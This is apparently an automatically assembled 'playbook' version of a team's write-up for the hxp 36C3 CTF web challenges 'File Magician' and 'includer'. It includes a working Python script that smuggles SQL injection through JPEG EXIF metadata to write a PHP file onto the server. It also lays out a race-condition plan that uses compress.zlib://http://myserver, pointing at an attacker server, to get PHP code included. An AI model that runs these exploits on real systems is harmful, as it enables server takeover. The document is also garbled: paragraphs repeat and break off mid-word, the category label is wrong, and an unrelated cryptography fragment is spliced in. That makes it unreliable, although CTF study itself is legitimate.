# hxp 36C3 CTF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-22687E38D30FEC6A`
> Repository: balsn/ctf_writeup
> Original path: 20191228-hxp36c3ctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20191228-hxp36c3ctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** 20191228 Hxp 36 C 3 CTF
**Difficulty:** 

## Description

The server source code snippet: It's obvious that it's vulnerable to SQL injection if we can control new finfo. The output seems to be the same with Linux command file, as they depends on the libmagic. Let's get some file info from my home directory: Bingo! The string GIMP 2.10.8 in EXIF data can be replaced with arbitrary text. We can execute any SQL statement now. It's also worth to mention: 1. PDO support multiple SQL statement 2. SQLlite ATTACH database can be used to write file 3. We have write access of the directory Here is the payload: The flag is <REDACTED_FLAG>.

## Concept

The server source code snippet: It's obvious that it's vulnerable to SQL injection if we can control new finfo. The output seems to be the same with Linux command file, as they depends on the libmagic. Let's get some file info from my home directory: Bingo! The string GIMP 2.10.8 in EXIF data can be replaced with arbitrary text. We can execute any SQL statement now. It's also worth to mention: 1. PDO support multiple SQL statement 2. SQLlite ATTACH database can be used to write file 3. We have write access of the directory Here is the payload: The flag is <REDACTED_FLAG>.

## Objective

Reproduce the documented solution for hxp 36C3 CTF and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- File Magician
- File Magician (command 2)
- File Magician (command 3)
- includer

## Tools

python, pwntools, file, radare2

## Phases

### analysis: File Magician

The server source code snippet: It's obvious that it's vulnerable to SQL injection if we can control new finfo. The output seems to be the same with Linux command file, as they depends on the libmagic. Let's get some file info from my home directory: Bingo! The string GIMP 2.10.8 in EXIF data can be replaced with arbitrary text. We can execute any SQL statement now. It's also worth to mention: 1. PDO support multiple SQL statement 2. SQLlite ATTACH database can be used to write file 3. We have w

```php
session_start();

if( ! isset($_SESSION['id'])) {
    $_SESSION['id'] = bin2hex(random_bytes(32));
}

$d = '/var/www/html/files/'.$_SESSION['id'] . '/';
@mkdir($d, 0700, TRUE);
chdir($d) || die('chdir');

$db = new PDO('sqlite:' . $d . 'db.sqlite3');
$db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
$db->exec('CREATE TABLE IF NOT EXISTS upload(id INTEGER PRIMARY KEY, info TEXT);');

if (isset($_FILES['file']) && $_FILES['file']['size'] file($_FILES['file']['tmp_name']). " ');";
    $db->exec($s);
    move_uploaded_file( $_FILES['file']['tmp_name'], $d . $db->lastInsertId()) || die('move_upload_file');
}
```

**Expected:** output seems to be the same with Linux command file, as they depends on the libmagic.

### analysis: File Magician (command 2)

The server source code snippet: It's obvious that it's vulnerable to SQL injection if we can control new finfo. The output seems to be the same with Linux command file, as they depends on the libmagic. Let's get some file info from my home directory: Bingo! The string GIMP 2.10.8 in EXIF data can be replaced with arbitrary text. We can execute any SQL statement now. It's also worth to mention: 1. PDO support multiple SQL statement 2. SQLlite ATTACH database can be used to write file 3. We have w

```bash
find ~ -exec file {} +

...

foobar.jpg: JPEG image data, JFIF standard 1.01, resolution (DPI), density 300x300, segment length 16, Exif Standard: [TIFF image data, little-endian, direntries=5, xresolution=74, yresolution=82, resolutionunit=2, software=GIMP 2.10.8, datetime=2019:05:10 21:21:39], baseline, precision 8, 1x1, components 3
```

**Expected:** output seems to be the same with Linux command file, as they depends on the libmagic.

### analysis: File Magician (command 3)

The server source code snippet: It's obvious that it's vulnerable to SQL injection if we can control new finfo. The output seems to be the same with Linux command file, as they depends on the libmagic. Let's get some file info from my home directory: Bingo! The string GIMP 2.10.8 in EXIF data can be replaced with arbitrary text. We can execute any SQL statement now. It's also worth to mention: 1. PDO support multiple SQL statement 2. SQLlite ATTACH database can be used to write file 3. We have w

```python
#!/usr/bin/env python3

import requests
import re
s = requests.session()

def sql(q):
    res = open('./1x1.jpg', 'rb').read().replace(b'GIMP', f'''
');{q};--
'''.strip().encode())
    return res

url = 'http://{target_ip}:8000/'
s.get(url)
files = {
    'file': ('foo.jpg', open('./1x1.jpg', 'rb').read())
}
s.post(url, files=files)

qs = [
"ATTACH DATABASE 'bar.php' AS j;CREATE TABLE j.k (f text);",
"ATTACH DATABASE 'bar.php' AS j;INSERT INTO j.k (f) VALUES ('');"
]
for q in qs:
    files = {
        'file': ('foo.jpg', sql(q))
    }
    s.post(url, files=files)
    s.get(url)
    r = s.get(url)
    print(q)
    print(r.text)
path = re.findall('href="(.*)/1"', r.text)[0]
print(url + path + '/bar.php')
r = s.get(url + path + '/bar.php')
print(r.text)
```

**Expected:** output seems to be the same with Linux command file, as they depends on the libmagic.

### analysis: includer

<?php declare(strict_types=1); $rand_dir = 'files/'.bin2hex(random_bytes(32)); mkdir($rand_dir) || die('mkdir'); putenv('TMPDIR='.DIR.'/'.$rand_dir) || die('putenv'); echo 'Hello '.$_POST['name'].' your sandbox: '.$rand_dir."\n"; try { if (stripos(file_get_contents($_POST['file']), '<?') === false) { include_once($_POST['file']); } } finally { system('rm -rf '.escapeshellarg($rand_dir)); } zend_string opened_path, php_stream_context *context STREAMS_DC) { struct php_gz_stream_data_t *self; php_s

Documented artifact:
In this challenge, it will create a directory as temporary directory with random name every request.

But it disables the http upload and session, so it is very hard to create a temporary file.

If we take a look at the php-src (https://github.com/php/php-src), we will find out that we can use `compress.zlib://` to upload a temporary file with arbitrary content.

In `ext/zlib/zlib_fopen_wrapper.c`:

**Expected:** It set the `STREAM_WILL_CAST` option.

and in the `main/streams/streams.c`:
...
The `_php_stream_open_wrapper_ex()` function will call the `php_stream_make_seekable_rel()` with `PHP_STREAM_PREFER_STDIO` flag if the `STREAM_WILL_CAST` option has been set.

Then in the `main/streams/cast.c`:

### analysis: includer (command 2)

<?php declare(strict_types=1); $rand_dir = 'files/'.bin2hex(random_bytes(32)); mkdir($rand_dir) || die('mkdir'); putenv('TMPDIR='.DIR.'/'.$rand_dir) || die('putenv'); echo 'Hello '.$_POST['name'].' your sandbox: '.$rand_dir."\n"; try { if (stripos(file_get_contents($_POST['file']), '<?') === false) { include_once($_POST['file']); } } finally { system('rm -rf '.escapeshellarg($rand_dir)); } zend_string opened_path, php_stream_context *context STREAMS_DC) { struct php_gz_stream_data_t *self; php_s

Documented artifact:
If the `PHP_STREAM_PREFER_STDIO` has been set, it will call the `php_stream_fopen_tmpfile()` to create temporary file.

So we can create our temporary file with arbitrary content now.

Our target is obvious:

1. Using `compress.zlib://http://myserver` to upload some trash, but don't close the connection
2. Using `.well-known../files/xxxxxxxxxxx/` to list our temporary file name (xxxxxxxxxxx is directory name)
3. Using `file_get_contents` to read the temporary file with another session
4. Because the temp file doesn't contain `<?`, so it will pass the check
5. Send our php code from the previous connection
6. Include the temp file with our php code

Because we need to send php code between `file_get_contents()` and `include()`, so we should race it! (step 3 ~ step 6)

And there is another problem, we need to get the directory name in the step 1, but the connection can't be closed.

To solve this problem, we use the `$_POST['name']` to stuff the php output buffer.

**Expected:** It set the `STREAM_WILL_CAST` option.

and in the `main/streams/streams.c`:
...
The `_php_stream_open_wrapper_ex()` function will call the `php_stream_make_seekable_rel()` with `PHP_STREAM_PREFER_STDIO` flag if the `STREAM_WILL_CAST` option has been set.

Then in the `main/streams/cast.c`:

### analysis: includer (command 3)

Bob: $y_1 = p\times O_A\times A$
* Bob -> Alice: $y_2 = y_1\times O_B\times B$
* Alice -> Bob: $y_3 = y_2\times O_A^{-1}\times A^{-1}$
* Now Bob can obtain $p$ by calculating $y_3\times O_B^{-1}\times B^{-1}$.

The paper said if only $O_A, O_B$ are used, then it'll be not secure enough because they are rotation matrix, and one can easily get $O_A, O_B$ from $y_1, y_2, y_3$. By adding **nonce matrix**  $A, B$ into this encryption system, it'll be secure enough. ***"the only identified way one can compromise the protocol security is by applying brute force attacks"*** , the paper said.

However, both $A, B$ are of form `[[a, b], [-b, a]`. They are simply scaled rotation matrices. Thus, both $O_A\times A$ and $O_B\time

**Expected:** It set the `STREAM_WILL_CAST` option.

and in the `main/streams/streams.c`:
...
The `_php_stream_open_wrapper_ex()` function will call the `php_stream_make_seekable_rel()` with `PHP_STREAM_PREFER_STDIO` flag if the `STREAM_WILL_CAST` option has been set.

Then in the `main/streams/cast.c`:

## Failed Approaches / Negative Results

- Inject lastIndexId(): However this function return type is [integer] (https://www.sqlite.org/c3ref/last_insert_rowid.html).
- Control lastIndexId(): Though SQLite accepts string in integer type, it does not apply to ROWID. It must be an integer.
- Insert and update: SQlite supports UPSERT, where we can possibly update values through a UPDATE statement SQL injection, but we don't have any UNIQUE field in that table.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20191228-hxp36c3ctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20191228-hxp36c3ctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
